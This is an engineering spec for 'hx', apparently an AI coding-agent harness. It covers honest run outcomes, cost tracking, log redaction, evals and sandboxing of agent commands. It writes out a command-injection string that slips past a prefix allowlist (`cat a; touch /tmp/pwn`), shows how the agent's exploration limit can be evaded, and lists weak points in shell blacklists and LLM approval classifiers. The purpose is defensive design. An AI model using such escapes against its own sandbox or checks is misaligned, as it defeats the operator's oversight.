# SPEC-0013 — Phase 9: truthfulness, measurement and robustness of the harness

- **Status:** partial (2026-10-06) — on `main` (merge in parentheses): waves 1–5 (`957c720`); wave 6 (`a56a373`): Q40, Q42, Q43 (with Q43.5, `7fb49bf`), Q44 (`c0e6335`, `79cd937`, `1ee4127`) and Q47; Q31 (default jail, `e328ec1`); audit of waves 1–5 fixed in R1–R7 (`691b93e`…`7896c4d`, §12); Q48 (memory/CPU governance, wave 7, `9d6e194`); Q49 (end of the run closes the memory, wave 8, [ADR-0022](../adr/ADR-0022-ciclo-de-vida-da-memoria-do-ai-memory-microcompactacao-compactacao-por-conclusao-e-divisao-por-projeto.md), `1672ce5`); Q50 (network as a profile permission, wave 9, `b9c88b2`); Q51 (inactivity limit, wave 10, `3ed0fa4`); Q52 (honest agentic mode, wave 11, `88aa908`); Q53 (command filter escapes, wave 12, `da6733f`); Q54 (per-call measurement and proxy noise, wave 13, `9c9f038`); Q55 (`auto` permission mode, wave 14, [ADR-0024](../adr/ADR-0024-modo-de-permissao-auto-agentes-decidem-dentro-do-jail-e-de-um-piso-deterministico.md), `ac3d1d8`); Q56 (asynchronous MCP, wave 15, [ADR-0025](../adr/ADR-0025-mcp-do-hx-como-plano-de-controle-assincrono-fora-do-jail.md), `1724560`); Q57 (lessons from the observatório runs, wave 16, `0be53db`); Q58 (`stream_options` rejected, wave 17, `e1a656a`); Q59 (`observatorio` eval suite, wave 18, `c171ffa`); Q60 (exhausted quota remembered, wave 19, `bb65272`). On branch `worktree-evals-ampliar` (`093019a`): Q61 (observatorio suite with 6 cases, wave 20) and Q62 (conditioned pending items measured, A80: Q26 cascade, Q29, Q33 and Q46 closed with data). Wave of 2026-10-07 on branch `feat/onda-2026-10-07`, by the operator's decision before the triggers: Q35 (already on `main`, guard tests), Q36 (`hx run --plan`), Q41 (stable → volatile order), Q46 (ai-memory ingest), M3 (real `spec` workflow) and SPEC-0017 (LSP) (A81–A85). Pending: the k=3 baseline of the 6 cases (Q61.5); M2 in case 08 of the smoke suite (frozen, A71) and the real `spec` workflow of M3 (§8.1).
- **Date:** 2026-10-03
- **Verified base:** `main` @ `3389b02` (includes the exploration limit in the `AgentLoop`)
- **Depends on:** ADR-0003, ADR-0007 (amendment for the exploration limit), ADR-0008,
  ADR-0009, ADR-0011 (**planned amendment**, see D1), ADR-0014, ADR-0016, ADR-0022 (Q49); SPEC-0004, SPEC-0011
- **Sources:** `pesquisas/reports/Júri de harnesses e melhorias do hx.md` (H01–H30),
  `pesquisas/reports/Revisão cética do hx.md` (18 improvements, here `RC-P0-1`…`RC-P2-18`),
  `pesquisas/reports/Top 10 harnesses de código.md` (only counts when a dossier confirms it),
  dossiers `pesquisas/juri-harnesses/*.verificado.md`
- **Planned implementation:** strict TypeScript, zero runtime dependencies in the core (T1/T2)

## 1. Problem

Two independent research efforts from October/2026 reached the same diagnosis by
different paths: hx has a competitive design (deterministic gates,
capabilities by intersection, exploration limit), but it **cannot tell "did it" from
"did not do it"** and it **does not measure what it spends**. Checked in the code of this base:

1. **The workflow lies about the result.** `src/workflows/implement.ts:31` and `:88`
   do `ok: result.ok || result.reason !== "budget_exceeded"`; the legacy path does the same
   in `src/orchestrator/machine.ts:518-522`. `max_iterations`, `interrupted` and the new
   `exploration_limit` go on to VALIDATE. An inconclusive review or one without a verdict
   returns `approved: true` (`machine.ts:778-796`). Run `20261003T135347-ee80f8`:
   0 writes, gates ok, run continues as a success.
2. **The just-merged exploration limit can be bypassed.** `countExecuted`
   (`src/kernel/loop.ts:419-427`, called at `:483`) resets the streak with any
   `mutates` tool, without looking at the result; `run_command` is `mutates: true`
   (`src/tools/shell.ts:60`).
3. **The security boundary of the default path is weak.** The allowlist matches a string
   prefix (`shell.ts:27-31`): `cat a; touch /tmp/pwn` passes with `cat` allowed. The
   timeout kills only `bash`, not the group (`src/operations/local.ts:34`; likewise
   `jail.ts:150`, `container.ts:102`).
4. **Cost is zero and the log leaks.** Without a price the cost becomes 0 without warning
   (`src/kernel/llm.ts:283-284`, src/config.ts:329); the `hx init` template has no
   `[prices]` (`src/cli-commands/init.ts:106-107`). Every `llm_call` records the whole
   prompt (`loop.ts:342`, and `llm_error` at `:293`); redaction exists only in the workers
   (`src/workers/runner.ts:82-89`).
5. **Infrastructure failures get confused with agent failures.** 5xx aborts without
   retry (`llm.ts:177-183`); 4 of the 5 observed `llm_error` are from local config/proxy;
   the report only says `halted_llm_error` (`src/workflows/runner.ts:146-148`).
6. **Nothing measures a change.** There is no regression suite (ROADMAP, "Open — long
   term"), and the demo's gates pass on a no-op — `outcome` does not serve as an oracle.

## 2. Goal and non-goals

### Goal

Deliver, in 5 parallelizable waves, the consolidated improvements from both research efforts:
first **do not lie, do not leak and know the cost** (wave 1), then **measure with a
baseline** (wave 2), and only then touch the loop's robustness (wave 3) and items
conditioned on data (waves 4–5). Each item becomes a task in the
`docs/templates/TAREFA.md` format, inheriting the `Qnn.k` criteria of this spec.

### Non-goals

Consolidated from Júri §6 and Revisão cética §3/§5; no wave implements them.

| Do not do | Origin | Reason |
|---|---|---|
| LLM loop judge, per-turn advisor, TTSR | Gemini; omp (Júri §6) | Puts an LLM in the path of a harness whose differentiator is being deterministic; Q03 and Q16 first have to prove in the suite that they are not enough |
| New "stop exploring" prompt heuristics before Q01+Q03 | RC §5 | Commit `31b71f3` shows that nudges and cuts without a correct outcome in the workflow do not change the result |
| Hashline as the main format; cascade of 9 replacers with Levenshtein/BlockAnchor | omp; OpenCode (Júri §6, RC §3) | Self-reported gains (single source); BlockAnchor applies in the wrong place; 0 failures in 8 `edit_file` in the runs |
| Plan mode by shell blacklist | Cline `command-guard.ts:15` | A blacklist always has a hole (`python -c`); if there is a plan, it is by capability (Q36) |
| PLAN phase + cheap Fusion-style executor **now** | Top 10 §5º; RC §3 | TAREFA.md already is the plan; without measured cost (Q06) one cannot know what "cheap" saves. Q36 stays P3 with a trigger |
| Swarm/tree of subagents, Agent Teams with a mailbox | Cursor; Cline (Júri §6, RC §5) | 0 uses of `delegate`/`spawn_team` in the runs; goes against ADR-0006 and arXiv 2512.08296 |
| Code mode / DAG of calls | goose; Pi; OpenCode | ~3× cost per point in goose's own table, single round |
| Compaction at 50% of the window | Gemini | Spends a summary early; in hx compaction has never fired (max. 37–48k tokens/call) |
| `steps = Infinity`, `MAX_TURNS = 1000`, `yolo` default | OpenCode/Kilo/Cline; goose; omp | The ceiling of 25 (`src/subagents/profiles.ts:32`) is right; headless needs a restrictive default |
| Silently truncating instructions | Codex `config/mod.rs:252-254` | Losing a rule without warning is an invisible failure; ceiling only with an event (Q37) |
| Hook that **lets through** on error/timeout | Copilot; Cursor `failClosed=false` | A gate that opens on failure is not a gate (Q19) |
| LLM classifier as the only approval barrier | goose SmartApprove; Cursor Auto-review | Probabilistic and injectable; at most an extra layer over capabilities and jail. **In `auto` mode (Q55), superseded by A50:** the barrier is the jail plus a deterministic floor, and the agent decides within them — no LLM classifier |
| "No permissions, use a container" | Pi `README.md:88-90` | hx already has `Operations` with a jail; do not regress |
| Telemetry to third parties / OTel only when paid | PostHog, Statsig, Cursor Enterprise | Local, personal harness; worsens the leak (Q09) |
| Cost in an opaque unit | Devin's ACU | Prevents cost per point; D1 sets equivalent USD |
| SWE-bench Verified and self-assigned N=1 benchmarks as an argument | Top 10; CursorBench; goose | Saturated/contaminated/without variance; hx only cites Q11 numbers with k≥3 |
| Eval infra that does not run | Cline (`evals/README.md:5,108`) | Better 5 tasks that run; a versioned baseline is the exit criterion of wave 2 |
| LLM measuring satisfaction as the main metric | Cursor | Expensive and non-deterministic; oracles and gates are the judge |
| Local→cloud handoff, VM per session, microVM/gVisor | Devin; Cursor cloud; RC §5 | Infra a personal harness does not have; microVM only if the jail fails against real adversarial use |
| Treating the 40:1 ratio as a defect; spill/compaction before measuring | Judges A/Me (Júri D11) | It is structural to chat completions; what is missing is measuring the cache (Q12), not cutting context |
| Recording the full prompt in every event "for debugging" | `loop.ts:342` | Quadratic log and leak; payload only by opt-in (Q09) |
| MCP client with tool search; LSP | Top 10 §4º/§6º; RC §3 | No run/task/ADR asks for it; the observed bottleneck is excessive exploration, not lack of navigation |
| Plugin marketplace/packaging | Top 10; RC §5 | A versioned `.hx/` is enough for individual use |
| Resuming the whole transcript | RC §3/§5 | Per-phase resumption with a handoff (Q24) covers it; the transcript is cost without measured gain |
| Using the market report as a source without a dossier | Top 10 | Three judges found errors ("Codex sandbox n/c", "hx com redação", TB 2.1 scoreboards) |

## 3. Ubiquitous language

| Term | Meaning |
|---|---|
| **Honest outcome** | Report `outcome` that distinguishes completed / made no progress / not reviewed / stopped due to infra |
| **Effect of a call** | `read`, `write` or `neutral`, decided by the tool's **result**, not by its name |
| **Equivalent USD** | Cost computed with the API price per token, even when the call comes out of a subscription (D1) |
| **Failure class** (`failureClass`) | `provider` · `config` · `env` · `agent` · `budget` · `user` |
| **Task oracle** | Deterministic `check.sh` of an eval task, which **fails on the initial repo** |
| **Track** | Set of items of a wave with exclusive files; becomes a subagent task in a worktree |

## 4. Decisions

| # | Decision | Rationale |
|---|---|---|
| D1 | **Cost = API equivalent** (price per token even on a subscription). A model without a price emits `cost_unknown` and the report marks `spend.usdKnown: false`, never a silent 0. **Planned amendment to ADR-0011**: written together with track W1-T4 | Operator's decision (2026-10-03); closes Júri gap 12 |
| D2 | **Only `completed` advances** from IMPLEMENT/CORRECT. `max_iterations`/`exploration_limit` without writes → `halted_no_progress`; `interrupted` → `halted_user` | RC-P0-1; `implement.ts:31,88` |
| D3 | The exploration effect is decided by the result: a write counts only with `ok:`; `run_command` is a read unless the tree changes (hash of `git status --porcelain` before/after) | Júri H08 ∩ RC-P0-5 (convergent) |
| D4 | LLM payload out of `events.jsonl` by default (count, sha256, size); `HX_LOG_PAYLOADS=1` re-enables it, always redacted | H04; RC-P1-12. RC-P1-12's "delta only" is discarded: without the payload the log already grows linearly |
| D5 | Eval verdict = the task's oracle **and** gates; no LLM in the verdict | Arbitrates H05 c2 ("gates only") × RC-P1-7 ("oracle"): the demo's gates pass on a no-op (run `20261003T135347`) |
| D6 | Every edit to `src/kernel/loop.ts` in a wave stays in a single track ("owner of the loop") | Operator's request; reduces conflicts |
| D7 | **Decided by the operator (2026-10-03): the default backend is `jail`**, failing closed without `ai-jail` on the PATH; `local` only by explicit opt-out (`[operations].backend = "local"`), and then the report warns `unsandboxed_run`. Details and the git mounting model in the 2026-10-03 addendum of ADR-0009 | Changes security behavior → operator's decision; `3944a88`, `af6d887` (merge `e328ec1`) |

### 4.1 Arbitrations between the reports (verified in this base)

| # | Divergence | Arbitration | Evidence |
|---|---|---|---|
| A1 | Cost: Júri P0 (H01) × RC P1 (P1-6) | **P0**, wave 1: without cost no subsequent wave is measured | `llm.ts:283-284` |
| A2 | RC: "there is no `[prices]` in hx's `config.toml`" | **Not confirmed** for the hx repo (`config.toml:39-44` has prices). Confirmed for the `init` template and for the demo | `init.ts:95-115` |
| A3 | Fallback: RC "only 429 and connection" × Júri D9 "timeout and connection too" | Júri is right: a fetch failure (including timeout) retries 1× and follows the chain; 429 goes to the fallback; 5xx/4xx abort | `llm.ts:170-183` |
| A4 | H12: "there is no run time ceiling" | **Not confirmed.** `maxWallSeconds` exists, is checked on every iteration and propagated to the children; it just comes disabled (0) and does not interrupt a tool in progress. Q20 covers the rest | `budget.ts:12,95,177`; `loop.ts:210`; `config.toml:59` |
| A5 | H30: `minimatch` used in `capabilities.ts` | **Not confirmed.** No `src/` imports it; only `.ai/hooks/protected_paths.ts:2`. Merged into Q32 | `package.json:35` |
| A6 | Resume: Júri P2 (H17) × RC P1 (P1-8) | **P1**, resumption **per phase** (RC design): the ROADMAP trigger ("execution drops due to instability") has already fired (runs `20260917T013626` 747k tokens, `20261002T005239` 337k). It stays in wave 4 because it depends on Q08 and touches `machine.ts` | `machine.ts:810`, `runner.ts:91` only write `state.json` |
| A7 | Truncated turn: C P0 × Júri P1 | **P1**: truncated JSON already becomes `ERRO` to the model | `src/tools/registry.ts:56-61` |
| A8 | Redaction: H04 P0 × RC-P1-12 P1 | **P0**: logs with the whole prompt were versioned in the demo's git | `loop.ts:342` |
| A9 | Eval: H05 P0 × RC-P1-7 P1 | **P0**, but wave 2 (depends on Q06 and Q08) | — |
| A10 | Exception in a gate: "undetermined" (Júri gap 11) | **Partially closed:** the exception bubbles up from the loop, `runWorkflow` rethrows (`runner.ts:155`) without calling `finish`; only `state.json` is written in the `finally`. There is no `report.json`. Q08/Q19 cover it | `hooks/registry.ts:68-80`; `runner.ts:155-158` |
| A11 | PLAN phase: H26 (P3) × RC "do not do" | **P3 conditioned** (Q36) with a trigger in §11 | — |
| A12 | Q40: "git inside ai-jail with a worktree fails" | **Confirmed, with nuance.** Real test (ai-jail in `~/.local/bin`): in a worktree whose main repository is outside what the jail mounts, `git status` exits 128 (`not a git repository`) both in the orchestrator mode (no capabilities) and in the workers' `--lockdown`; in lockdown it fails even with `--map` of the main repository. In the default mode the worktree works if the main one is mounted (which is the case for worktrees under `$HOME`, which the default mode exposes). ai-jail also creates `.ai-jail` at the mounted root, which shows up as `??` in `git status` | `test/workflows/wiki-git.test.ts` "Q40.4"; `src/operations/jail.ts:37-48` |
| A12b | Review of A12 after Q31 (`af6d887`) | **Resolved.** `hx` discovers the common `.git` on the host and mounts it per entry (writes only in `objects/`, `refs/heads/`, `logs/` and in the worktree's gitdir; `hooks/` and `config` read-only); `--no-save-config` avoids the `.ai-jail` at the root. The worktree now responds to git in both modes (orchestrator: status/add/commit/diff; worker: status/diff, add/commit fail closed); Q40.4 was rewritten to prove this | `test/workflows/wiki-git.test.ts` "Q40.4"; `test/operations/jail-git.test.ts` "Q31.6"–"Q31.9" |
| A13 | Q41: "CLIProxy may not pass on `cached_tokens`" (L6) | **Closed positively.** Two identical real calls (system of ~7.3k tokens, `claude-haiku-4-5-20251001`): 1st `prompt_tokens_details = {cached_tokens: 0, cached_creation_tokens: 7313}`, 2nd `{cached_tokens: 7313, cached_creation_tokens: 0}`. Q12 and Q41 can measure `cacheHitRate` | probe of 2026-10-03, `usage` of the OpenAI-compatible response |
| A14 | Q43: "the ai-memory exporter fails silently" | **Confirmed.** `MemoryExporter.subscriber` did `void client.observe(...).catch(() => undefined)` (`main` @ `885d11a`, `src/memory/exporter.ts:42`): a network error or HTTP ≠ 2xx disappears. Aggravating factor measured on this machine: the default `[memory].url = http://127.0.0.1:7077` (src/config.ts:36) does not listen; the local ai-memory server listens on another port and answers 404 to `POST /observe` — the HTTP contract of `src/memory/client.ts` is not what this server exposes | `curl` on 2026-10-03; `src/memory/client.ts:93-110` |
| A15 | Q43: ai-memory project scope | **Divergent.** hx uses `[memory].project` or `basename(projectRoot)` (src/config.ts:363) — in a worktree that becomes the worktree's name (e.g. `agent-a6e59a…`), not `hx`. The MCP server resolves the project by `shared_slot` (last active): in this session it resolved `hx`; in the originating session it resolved `robertof1lho`. Neither is stable; Q43.5 requires an explicit `project` when `[memory]` is on | `memory_status` on 2026-10-03 (`resolved_by: shared_slot`) |
| A16 | Q45: "ai-memory handoff only at the end of the run" | **Imprecise.** There is no automatic handoff: there are the `memory_handoff_create`/`_claim` tools (`src/memory/tools.ts:37,57`), which the agent calls; the convention (SPEC-0010 F27) is to claim in the 1st phase and create in the last. The boundary with Q24 still holds | `test/workflows/memory-handoff.test.ts` |
| A17 | Q43: premise "the jail needs to allow loopback for ai-memory", revalidated against Q38 (network by domain) | **Holds only for the whole jail; not for workers.** Q38's SOCKS5 gateway only applies to workers (with `capabilities`: `--lockdown --no-network`, egress only through a unix socket, only a domain on port 443 with a public IP; `loopback:<porta>` keeps failing closed). The exporter runs in the orchestrator process, outside the workers' jail, so it is not affected by it. For `.mcp.json` (`ai-jail -- hx mcp`, whole jail without `capabilities`) the original premise still holds: the loopback of `[memory].url` and `token_env` need to be allowed. **Verified by reading the code, WITHOUT a runtime test** | reading of `src/operations/jail.ts` (`parseNetworkAllowlist`, `jailArgv`) and `.mcp.json` |
| A18 | Workers in `--lockdown` (premise of A12, A17, Q44 and of the ADR-0009 addendum) | **Refuted by measurement; supersedes the lockdown part of A12/A17.** ai-jail 1.21's `--lockdown` mounts the whole project **read-only** and **discards** `--map`/`--rw-map` (measured with `--dry-run -v`): no worker could write, not even in `write_paths`, and `.env` was readable. Therefore the worker runs in **non-lockdown mode with explicit flags** (`--no-network`, `--no-inherit-env`, no GPU/docker/display/ssh, `/sys` masks) and mounting per path: `read_paths` ro, `write_paths` rw (the ro sliced so it never contains a rw), secrets with `--mask`, empty HOME and a disposable cwd. The worker's file tools run in the hx process under the `scoped-fs` policy (glob scope, realpath, secrets); the **write** goes through that policy and is executed in the jail, where only the `write_paths` are writable, with a check that it persisted; only `run_command` runs entirely in the jail. A17 still holds regarding the exporter (outside the jail) and the SOCKS5 gateway (the worker's only network egress) | `1ee4127`; `src/operations/jail.ts` (`scopedMountPlan`, `HARDEN_FLAGS`, `jailArgv`); `src/workers/scoped-fs.ts`; `test/workers/scoped.test.ts` "Q44.14"; `test/workers/wiki-curator.test.ts` "Q44.13" |
| A19 | Q48 (proposal from the peer session): "ai-jail does not limit memory; `rlimits.rs` only NPROC/NOFILE/CORE/FSIZE, `RLIMIT_AS` deliberately out" (read in the v2.6.4 source) | **Confirmed for the 1.21 installed here**, measured and not just read: `--rlimits` comes on (`src/operations/jail.ts:262`) and inside the jail `ulimit -a` gives `-u 4096`, `-n 65536`, `-c 0`, with `-v`, `-m`, `-d` and `-t` unlimited. The jail process stays in its caller's cgroup, so a scope around hx covers the jail. hx's `Budget` only limits tokens, USD, time and counts (`src/kernel/budget.ts:14-27`); nothing in `src/operations/` limited RAM/CPU | `ai-jail --dry-run -v` and `ai-jail -- bash -c 'ulimit -a; cat /proc/self/cgroup'` on 2026-10-04 |
| A20 | Q48: scope ceilings `MemoryMax + MemoryHigh + CPUQuota + TasksMax`, and `OOMScoreAdjust` invalid in a scope | **Divergent on three measured points; the rest confirmed.** (a) `systemd-run --user --scope -p MemoryMax -p MemoryHigh -p CPUQuota -p TasksMax` works (systemd 261; `memory.max`, `memory.high`, `cpu.max`, `pids.max` applied) and `OOMScoreAdjust` is rejected (`Unknown assignment`): hx writes `oom_score_adj = 500` on its own process, inherited by the children. (Amended 2026-10-21, Q48 OOM amendment: tools at 1000, hx at its inherited value.) (b) **`MemoryMax` alone limits nothing here:** with 32 GB of swap, a 200 MB process under a 64 MB ceiling "survived via swap"; hence `MemorySwapMax=0` (the `hx-vm-wizard.sh` prototype has the same gap). (c) **`MemoryHigh` goes away:** without swap, anonymous memory above it is not reclaimable and the process stays throttled until the timeout (exit 124 in 30 s) instead of dying in the OOM (137 without `MemoryHigh`). (d) **`OOMPolicy=continue`:** the default `stop` brings down the whole scope, hx included (SIGTERM, 143), on a child's 1st OOM, and the run would never get to record `halted_resources`. The four effective ceilings are `MemoryMax`, `MemorySwapMax=0`, `CPUQuota`, `TasksMax` | `scopeArgv` in `src/kernel/resources.ts:255`; `test/kernel/resources.test.ts` "Q48.3", "Q48.4" |
| A21 | Q48: "tool processes and the hx process run under `systemd-run --user --scope`" | **Done another way:** instead of wrapping each command (ceiling multiplied per command and per parallel worker; hx heap left out) or re-executing hx inside `systemd-run` (fragile argv in the compiled executable, `/$bunfs/`), hx **moves its own process** into an `hx-run-*.scope` scope with `busctl --user call … StartTransientUnit` and `PIDs=[pid]`. Tools, ai-jail, gates and `bun test` are children and add up under the same run ceiling. Since hx stays alive after a child's OOM, it reads `memory.events` (`oom_kill`) from its own cgroup. A scope without a delegated controller (the unit is created, but `memory.max` does not exist) counts as having no ceiling | `enterScope`, `missingControllers` in `src/kernel/resources.ts:323-379` |
| A22 | Q48: "`flock` on `$XDG_RUNTIME_DIR/hx-run.lock`" | **Lock by exclusive file (`wx`) with pid and token, not `flock`:** Bun does not expose `flock` without FFI (T1). What `flock` would give (release when the owner dies) comes from checking the pid: a dead owner (OOM, SIGKILL) counts as a stale lock and is taken over. The run's children inherit `HX_RUN_TOKEN` and neither compete for the lock nor create a scope: they inherit the parent's (a `bun run check` inside the run, an `hx check` in the gate) | `acquireRunLock`, `govern` in `src/kernel/resources.ts:185,481` |
| A23 | Q48 E: "gates and `bun test` under the same ceiling; consider `--smol`; limit the gates' parallelism" | **Ceiling: yes, by construction (A21). Parallelism: it is already 1:** `runGates` runs the gates in sequence (`src/validation/gates.ts:111`). **`--smol` does not go in:** it trades memory for more frequent GC, without measurement in this repo; the gate command is project config. **Outside the lock and the scope** stay `hx mcp` (a long-lived server; locking would block every run with Claude Code open) and the interactive TUI: residual risk | reading of `src/validation/gates.ts`, `src/cli.ts` |
| A24 | Q48 A: "load above `max_load` refuses the run", with a default derived from the CPUs | **Load off by default (`max_load = 0`), opt-in.** The branch's 1st CI failed on macOS: the runner had a 1-min load of 19.65 on 5 CPUs, and the 2 × CPUs default (10) refused `hx check`/`hx run` in tests that have nothing to do with resources. Load measures the run queue (on macOS it counts differently), not memory; the run's own CPU already has a ceiling in `CPUQuota`. Admission by memory stays on (10% of RAM) and does not apply without `/proc/meminfo` | CI `37255508476` (macos-latest); `defaultResources` in `src/kernel/resources.ts` |
| A25 | Q49 (request): "emit the end of session where the run concludes (today `wikiCloseout`)" | **Done in `run_end`, not in `wikiCloseout`.** `session-end` already went out on `run_end`/`agentic_run_end` since `43ac01d` (`src/memory/client.ts:218`), for every outcome; `wikiCloseout` (`src/workflows/implement.ts:102,112,154`) only runs on the approved paths and is a no-op without a wiki, so emitting there would duplicate the event (violates Q49.1) and skip runs without a wiki and the agentic mode. **Real gap found:** the send was fire-and-forget and `hx run`/`hx resume` exit with `process.exit` right afterwards, cutting off the `session-end`; now the CLI waits for the closing with a 15 s ceiling (`flushMemory`, `src/cli.ts:59`) | code reading; `test/memory/hook-contract.test.ts` "Q49.1" |
| A26 | Q49: evidence from the originating session (85% raw, 91% from pre/post-tool-use, 34 open handoffs and 31 expired, largest project = workspace root) | **Checked through the API, without reading the database** (2026-10-05, ai-memory 2.4.0 at `127.0.0.1:49374`). Confirmed: `session-end` creates "summary page + open handoff" (`journalctl --user -u ai-memory`, page `sessions/<uuid>.md`), and the `memory_handoff_list` row carries `from_session_id` and `state`; `memory_forget_sweep` in `dry_run` gives `observations_prunable: 0` (consistent with `observation_retention_days = 0`). In the `hx` project: 16 open handoffs, all from `claude-code`, none from `hx`; 13,979 observations in 55 sessions. **Not re-measured:** the percentages and the totals of the whole database (they would require reading the SQLite). **Divergent for hx:** hx never opens a session at the workspace root — the project is `[memory].project` or the name of the `config.toml` root; the measured mix comes from Claude Code's hooks, outside hx | `curl` on `/healthz`, `tools/list`, `memory_handoff_list`, `memory_status`, `memory_forget_sweep {dry_run}` |
| A27 | Q49.2: accept or cancel the completed session's handoff | **Accept** (`memory_handoff_accept` with `handoff_id`): changes the state to `accepted`. The server's `cancel` marks `expired`, and the operator defined closing as accepting, not discarding. Only `completed*` (includes `completed_unreviewed`, which concludes the run) closes; `halted_*` **and `failed_*`** leave the handoff open (pending work). The handoff is found by `from_session_id = sessionUuid(runId)`, with up to 5 attempts every 300 ms (the server processes the `session-end` in a queue); another session's handoff is never accepted | `acceptOwnHandoff` in `src/memory/exporter.ts:255`; `test/memory/closeout.test.ts` "Q49.2" |
| A28 | Operator's requirement (2026-10-05) × ADR-0022: "no path deletes history without my consent" | **The requirement wins where they conflict.** hx implements no automatic pruning, expiration or compaction: closing only changes state (accept) and writes (record); the only path that deletes is `hx memory prune`, which shows first and requires `--yes` (Q49.9). **Resolved by the ADR-0022 amendment (2026-10-05, `dfe20e9`):** the ADR now says that no history is deleted without the operator's consent (not installation, not timer, not server), that closing a handoff is changing state and that the daily timer only does backup, report (`forget-sweep --dry-run`) and `compact` (which does not delete rows). The "nothing deletes on its own" guarantee also depends on the ai-memory server config, which runs a scheduled *forget sweep* with no flag to turn it off: `observation_retention_days = 0`, `cold_threshold = 0.0` and `hard_delete_after_days = 36500` neutralize it (ADR-0022). Left to amend in the ADR: the sentence on line 34 ("O bruto é apagado quando a tarefa termina") still contradicts the amendment | operator's requirement; `test/memory/closeout.test.ts` "Q49.9"; `test/cli/memory.test.ts` "Q49.9" |
| A29 | Q49.8: small session record × M2 (free task text does not go to ai-memory, `src/memory/exporter.ts:9`) | **Two places.** (a) Local line in `<runsDir>/memory-sessions.jsonl` (`runId`, session, project, title = 1st line of the task redacted to 80 characters, outcome, start/end, cost, files touched by `write_file`/`edit_file`, `report.json`, accepted handoff), written even with ai-memory down (never zero trace) and listed by `hx memory sessions`. (b) Pinned page `hx-sessions/<runId>.md` in ai-memory with the same fields **without the title** (M2); pinned and `semantic`, decay does not remove it. Files touched by a worker/`claude -p` do not go in (only the hx loop's tools): residual risk | `close`/`sessionPage` in `src/memory/exporter.ts:213,347`; `test/memory/closeout.test.ts` "Q49.8" |
| A30 | Q49.3: `lean` profile and default | **`[memory].profile = "lean"`** removes `tool_call` from the export and forces `capture_tool_io = false`; **the default stays `default`** (compatible: whoever already turns memory on does not lose `post-tool-use`, which on the server stores only the tool name). An unknown value is rejected in `loadConfig`. The session record still sees `tool_call` (it just does not export it) | `src/memory/exporter.ts:139`; src/config.ts:365; `test/memory/closeout.test.ts` "Q49.3" |
| A31 | Q49.5: `[memory].enabled` without `[memory].project` — strong warning or refusal | **Refusal of the memory, not of the run.** Without an explicit project the run neither exports nor registers the `memory_*` tools (`memoryActive`, src/config.ts:375), emits `memory_skipped {reason: project_implicit}` and `hx doctor` shows "DESLIGADA" (text and `active: false` in the JSON). Before, it fell back to `basename(root)` — in a worktree, the worktree's name (A15) — and wrote to the wrong project; refusing is the smallest safe and reversible default (just set the project). No run is refused | `src/orchestrator/machine.ts:292,313,402`; `test/orchestrator/e2e-fake-llm.test.ts` and `test/cli.test.ts` "Q49.5" |
| A32 | Q49.9: how to delete with consent | **`hx memory prune` delegates to the server's `memory_forget_sweep`**, always first in `dry_run` (lists what would go); only with `--yes` **and** something to remove does it call the real sweep. No interactive confirmation (the command runs the same in a TTY and in a script). The server's sweep has a TTL step that deletes even a pinned page with `expires_at`; hx does not write `expires_at` on session pages | `prune` in `src/cli-commands/memory.ts:38`; description of `memory_forget_sweep` in `tools/list` |
| A33 | Q50 (finding measured on 2026-10-05): "the `hx run` jail has no network" (HANDOFF, `<run_context>`) | **Refuted for the orchestrator mode; valid only for workers.** `jailArgv` without capabilities did not pass `--no-network` (`main` @ `f1025bd`, `src/operations/jail.ts:392-395`), so the operator's `~/.ai-jail` applied (`network = true`): from inside the jail, `curl https://proxy.golang.org/` answered 200 — and the `run_command` of `main`/`implementer`/`reviewer`/`reader` and the gates run in that mode. The `<run_context>` said "not restricted by hx (ai-jail defaults for the operator's machine)". Fixed: explicit `--no-network` in the orchestrator mode too (`src/operations/jail.ts:396`); loopback stays up (measured: a local server inside the jail answers), so tests with a server on `127.0.0.1` stay green | `test/operations/jail.test.ts` "NET.1" (argv and real `curl`) |
| A34 | Q50 × Q38: is the research network a domain allowlist (Q38's SOCKS gateway) or the open internet? | **Open internet, with logging (operator's decision, 2026-10-05).** The allowlist does not serve research (the destination is not known in advance) and Q38 only serves SOCKS clients in the shell. The internet comes in as a **tool** (`web_fetch`/`web_search`) in the hx process, not as jail network: every profile's shell stays without network, each access becomes `web_access` and the SSRF guard lives in the code. Q38 stays as it is (worker shell allowlist) | `src/tools/web.ts:76`, `:351` |
| A35 | Q50: where the permission lives — agent profile × worker policy × Q38's `network` field | **In both, with the same `none`/`open` vocabulary.** Profile: `network:` in the frontmatter (`src/subagents/profiles.ts:20`). Worker: `network = "none"`/`"open"` as a string; Q38's host list is still accepted in the same field and implies `none` (`src/workers/config.ts:87`) — compatible with every existing policy. Vanilla ceiling: only `researcher` reaches `open` (`config.ts:102`); never delegable by grant. Every choice of a profile's tools goes through `profileTools` (`profiles.ts:32`), which removes `web_*` from a profile without `open` even when it lists no tools (before, a profile without a list received the whole registry) | `test/subagents/profiles.test.ts`, `test/workers/config.test.ts` "NET.2/NET.3" |
| A36 | Q50: search without a key — DuckDuckGo HTML × paid API | **DuckDuckGo HTML** (`https://html.duckduckgo.com/html/?q=`), the operator's choice: no key and no cost; the parser reads `result__a`/`result__snippet` and discards ads (`y.js`). Accepted risk: the engine may rate-limit or change the HTML; `web_search` then returns `ERROR: … no results` instead of inventing | `src/tools/web.ts:304`; real probe of 2026-10-05 (10 results for "bun runtime") |
| A37 | Q51: failure class of `halted_idle` — `env` or `agent` | **`env`.** Every agent decision emits an event (`llm_call`, `tool_call`, `delegate`…); an hour without any event means nothing in the run moved: a command, `claude -p`, worker or provider stuck beyond its own timeout. It is neither the model's choice (`agent`) nor a spending overrun (`budget`, which stays with `time_limit`). Consistent with `halted_resources` (Q48): environment cause, resumable | `failureClassOf` in `src/workflows/types.ts`; `finishAgentic` in `src/orchestrator/machine.ts`; `test/orchestrator/idle.test.ts` "IDLE.2" |
| A38 | Q51 × Q20.3: with `max_wall_seconds` on by default, the child of `delegate`/`spawn_team` inherited **30%** of the wall time (`childBudget`) — 54 min out of 3 h | **Wall time is no longer sliced:** the child receives the run's ceiling and the parent's remaining deadline (Q20.3 still holds). With the slice, a child that is working would be stopped at 54 min, against the operator's rule ("if it is working, it keeps going"); a stalled child is covered by the idle watchdog, which belongs to the run and sees the child's events. Cost, tokens and calls stay sliced | `childBudget`/`childBudgetFrom` in `src/kernel/budget.ts`; `test/kernel/budget.test.ts` "IDLE (A38)" |
